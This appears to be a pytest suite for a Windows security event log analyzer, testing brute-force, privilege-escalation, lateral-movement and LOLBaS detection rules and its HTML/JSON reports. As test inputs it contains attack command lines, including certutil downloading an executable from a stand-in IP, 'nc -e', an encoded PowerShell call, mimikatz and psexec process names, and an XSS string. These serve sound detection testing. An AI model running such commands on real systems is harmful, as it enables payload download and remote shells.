import json
import subprocess
from datetime import datetime, timedelta

import pytest

import log_analyzer as la

BASE = datetime(2026, 4, 24, 9, 0, 0)


def ts(minutes: float = 0, seconds: float = 0) -> str:
    return (BASE + timedelta(minutes=minutes, seconds=seconds)).isoformat()


def failure(minute: float, ip: str = "10.0.5.44", user: str = "admin") -> dict:
    return {"TimeCreated": ts(minute), "IpAddress": ip, "TargetUserName": user}


# ─── parsing ────────────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    ("raw", "expected"),
    [
        ("2026-04-24T09:00:00", BASE),
        # PowerShell 'o' format has 7 fractional digits; falls back to the first 19 chars
        ("2026-04-24T09:00:00.1234567-03:00", BASE),
        ("", None),
        ("not-a-date", None),
    ],
)
def test_parse_datetime(raw, expected):
    result = la.parse_datetime(raw)
    if expected is None:
        assert result is None
    else:
        assert result.replace(tzinfo=None, microsecond=0) == expected


def test_parse_datetime_zulu_suffix():
    result = la.parse_datetime("2026-04-24T09:00:00Z")
    assert result is not None and result.utcoffset() == timedelta(0)


def test_parse_ps_json_variants():
    assert la.parse_ps_json("") == []
    assert la.parse_ps_json("[]") == []
    assert la.parse_ps_json('{"EventId": 4625}') == [{"EventId": 4625}]
    assert la.parse_ps_json('[{"a": 1}, {"a": 2}]') == [{"a": 1}, {"a": 2}]
    assert la.parse_ps_json("42") == []


def test_build_ps_command():
    cmd = la.build_ps_command(4625, "2026-04-24T00:00:00", max_events=100)
    assert "Id        = 4625" in cmd
    assert "[datetime]::Parse('2026-04-24T00:00:00')" in cmd
    assert "-MaxEvents 100" in cmd


def test_get_events_mocks_powershell(monkeypatch):
    payload = json.dumps([{"TimeCreated": ts(), "EventId": 4625}])

    def fake_run(cmd, **kwargs):
        assert cmd[0] == "powershell.exe"
        return subprocess.CompletedProcess(cmd, 0, stdout=payload, stderr="")

    monkeypatch.setattr(la.subprocess, "run", fake_run)
    assert la.get_events(4625) == [{"TimeCreated": ts(), "EventId": 4625}]


def test_get_events_without_powershell(monkeypatch):
    def fake_run(cmd, **kwargs):
        raise FileNotFoundError

    monkeypatch.setattr(la.subprocess, "run", fake_run)
    assert la.get_events(4625) == []


@pytest.mark.parametrize(("argv", "hours"), [(["x"], 24), (["x", "48"], 48), (["x", "abc"], 24)])
def test_parse_hours_arg(argv, hours):
    assert la.parse_hours_arg(argv) == hours


# ─── detection rules ────────────────────────────────────────────────────────


def test_brute_force_triggers_once_per_source_within_window():
    events = [failure(m) for m in range(6)]
    alerts = la.detect_brute_force(events)
    bf = [a for a in alerts if a["type"] == "Brute Force"]
    assert len(bf) == 1
    assert bf[0]["source_ip"] == "10.0.5.44"
    assert bf[0]["count"] == la.BRUTE_FORCE_THRESHOLD
    assert bf[0]["severity"] == "High"


def test_brute_force_respects_sliding_window():
    # one failure every 4 minutes: at most 4 inside any 15-minute window
    events = [failure(m * 4) for m in range(8)]
    alerts = la.detect_brute_force(events)
    assert not [a for a in alerts if a["type"] == "Brute Force"]


@pytest.mark.parametrize("ip", ["-", "127.0.0.1", "::1", ""])
def test_brute_force_ignores_local_sources(ip):
    events = [failure(m, ip=ip, user=f"u{m}") for m in range(10)]
    assert la.detect_brute_force(events) == []


def test_account_attack_needs_double_threshold():
    events = [failure(m * 30, ip=f"10.0.0.{m}", user="svc_sql") for m in range(10)]
    alerts = la.detect_brute_force(events)
    assert [a["type"] for a in alerts] == ["Account Attack"]
    assert alerts[0]["count"] == 10
    assert alerts[0]["timestamp"] == ts(9 * 30)
    assert la.detect_brute_force(events[:9]) == []


def test_privilege_escalation_flags_suspicious_process_after_4672():
    priv = [{"SubjectUserName": "Admin", "TimeCreated": ts()}]
    procs = [
        {
            "SubjectUserName": "admin",
            "NewProcessName": r"C:\Tools\mimikatz.exe",
            "TimeCreated": ts(seconds=30),
        },
        {
            "SubjectUserName": "admin",
            "NewProcessName": r"C:\Windows\System32\certutil.exe",
            "TimeCreated": ts(seconds=60),
        },
    ]
    alerts = la.detect_privilege_escalation(priv, procs)
    assert [(a["severity"], a["process"].split("\\")[-1]) for a in alerts] == [
        ("Critical", "mimikatz.exe"),
        ("High", "certutil.exe"),
    ]
    assert "within 30s" in alerts[0]["detail"]


def test_privilege_escalation_ignores_benign_late_or_earlier_processes():
    priv = [{"SubjectUserName": "admin", "TimeCreated": ts()}]
    procs = [
        # benign process right after privilege grant
        {"SubjectUserName": "admin", "NewProcessName": "notepad.exe", "TimeCreated": ts(0, 5)},
        # suspicious but outside 120 s
        {"SubjectUserName": "admin", "NewProcessName": "psexec.exe", "TimeCreated": ts(5)},
        # suspicious but before the 4672
        {"SubjectUserName": "admin", "NewProcessName": "psexec.exe", "TimeCreated": ts(-1)},
        # suspicious but other user
        {"SubjectUserName": "bob", "NewProcessName": "psexec.exe", "TimeCreated": ts(0, 5)},
    ]
    assert la.detect_privilege_escalation(priv, procs) == []


def test_lateral_movement_type3_from_multiple_sources():
    events = [
        {"LogonType": 3, "TargetUserName": "jdoe", "IpAddress": ip, "TimeCreated": ts(i)}
        for i, ip in enumerate(["10.0.0.3", "10.0.0.1", "10.0.0.2", "10.0.0.1"])
    ]
    # noise: interactive logon, machine account, loopback
    events += [
        {"LogonType": 2, "TargetUserName": "jdoe", "IpAddress": "10.0.0.9"},
        {"LogonType": 3, "TargetUserName": "SRV01$", "IpAddress": "10.0.0.7"},
        {"LogonType": 3, "TargetUserName": "jdoe", "IpAddress": "127.0.0.1"},
    ]
    alerts = la.detect_lateral_movement(events)
    assert len(alerts) == 1
    assert alerts[0]["source_count"] == 3
    assert alerts[0]["sources"] == ["10.0.0.1", "10.0.0.2", "10.0.0.3"]
    assert alerts[0]["timestamp"] == ts(3)


def test_lateral_movement_below_threshold():
    events = [
        {"LogonType": "3", "TargetUserName": "jdoe", "IpAddress": ip}
        for ip in ["10.0.0.1", "10.0.0.2"]
    ]
    assert la.detect_lateral_movement(events) == []


def test_account_creation_and_audit_log_cleared():
    created = la.detect_account_creation(
        [{"TargetUserName": "backdoor", "SubjectUserName": "admin", "TimeCreated": ts()}]
    )
    assert created[0]["detail"] == "New local account 'backdoor' created by 'admin'"
    cleared = la.detect_audit_log_cleared([{"SubjectUserName": "admin", "TimeCreated": ts()}])
    assert cleared[0]["severity"] == "Critical"
    assert cleared[0]["event_ids"] == [1102]


def test_account_lockouts_severity_by_count():
    events = [{"TargetUserName": "alice", "TargetDomainName": "WS01"}] * 5
    events += [{"TargetUserName": "bob", "TargetDomainName": "WS02"}]
    alerts = {a["target_user"]: a for a in la.detect_account_lockouts(events)}
    assert alerts["alice"]["severity"] == "Critical" and alerts["alice"]["count"] == 5
    assert alerts["bob"]["severity"] == "High"
    assert "Caller machine: WS02" in alerts["bob"]["detail"]


@pytest.mark.parametrize(
    ("cmdline", "expected"),
    [
        ("certutil -urlcache -f http://x/payload.exe", True),
        ("powershell -enc SQBFAFgA", True),
        ("rundll32.exe shell32.dll,Control_RunDLL", False),
    ],
)
def test_has_suspicious_cmdline(cmdline, expected):
    assert la.has_suspicious_cmdline(cmdline) is expected


def test_suspicious_processes_in_events():
    events = [
        {"NewProcessName": r"C:\Temp\nc.exe", "SubjectUserName": "eve", "CommandLine": "nc -e"},
        {
            "NewProcessName": r"C:\Windows\System32\certutil.exe",
            "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe a.exe",
        },
        {
            "NewProcessName": r"C:\Windows\System32\certutil.exe",
            "CommandLine": "certutil -hashfile x",
        },
        {"NewProcessName": r"C:\Windows\notepad.exe", "CommandLine": "notepad http://x"},
    ]
    alerts = la.detect_suspicious_processes_in_events(events)
    assert [(a["type"], a["severity"]) for a in alerts] == [
        ("Known Malware Process", "Critical"),
        ("LOLBaS Abuse", "High"),
    ]


def test_run_detections_sorts_by_severity_then_time():
    events = {
        la.EID_ACCOUNT_CREATED: [{"TargetUserName": "x", "TimeCreated": ts(1)}],
        la.EID_AUDIT_CLEARED: [{"SubjectUserName": "y", "TimeCreated": ts(2)}],
        la.EID_ACCOUNT_LOCKED: [{"TargetUserName": "z", "TimeCreated": ts(0)}],
    }
    alerts = la.run_detections(events)
    assert [a["severity"] for a in alerts] == ["Critical", "High", "Medium"]


# ─── reports ────────────────────────────────────────────────────────────────


def test_render_html_report_escapes_event_data():
    alerts = [
        {
            "type": "Account Created",
            "severity": "Medium",
            "timestamp": ts(),
            "target_user": "<script>alert(1)</script>",
            "detail": "New local account '<b>x</b>' created by 'admin'",
            "event_ids": [4720],
        }
    ]
    page = la.render_html_report(alerts, "DC01", "2026-04-24 10:00:00")
    assert "<script>alert(1)</script>" not in page
    assert "&lt;script&gt;" in page
    assert "2026-04-24 09:00:00" in page
    assert "Event Log Analysis — DC01" in page


def test_render_html_report_empty():
    page = la.render_html_report([], "DC01", "2026-04-24 10:00:00")
    assert "No attack patterns detected." in page


def test_json_report_written(tmp_path, monkeypatch):
    monkeypatch.setattr(la.socket, "gethostname", lambda: "DC01")
    out = tmp_path / "r.json"
    la.generate_json_report([{"type": "t", "severity": "High"}], str(out))
    data = json.loads(out.read_text(encoding="utf-8"))
    assert data["hostname"] == "DC01"
    assert data["total_alerts"] == 1
